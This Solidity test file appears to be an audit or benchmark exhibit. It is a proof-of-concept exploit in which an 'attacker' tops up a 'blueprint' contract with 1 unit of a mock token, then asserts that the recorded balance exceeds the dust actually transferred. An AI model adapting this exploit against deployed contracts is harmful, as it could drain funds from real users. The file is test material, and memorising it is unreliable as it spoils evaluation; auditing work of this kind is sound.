// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_256_L06_r1 is ExhibitHarness {
    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        _setupPayment();

        address attacker = address(0xA77AC4);
        mockToken.mint(attacker, 1);

        vm.startPrank(attacker);
        mockToken.approve(address(blueprint), 1);
        blueprint.userTopUp(address(mockToken), 1);
        vm.stopPrank();

        // Harmful outcome claimed: tiny dust input drives accounting inconsistent
        // (i.e. top-up recorded exceeds amount actually transferred).
        uint256 recorded = blueprint.userTopUpMp(attacker, address(mockToken));
        assertGt(recorded, 1, "top-up accounting matched transferred dust amount");
    }
}
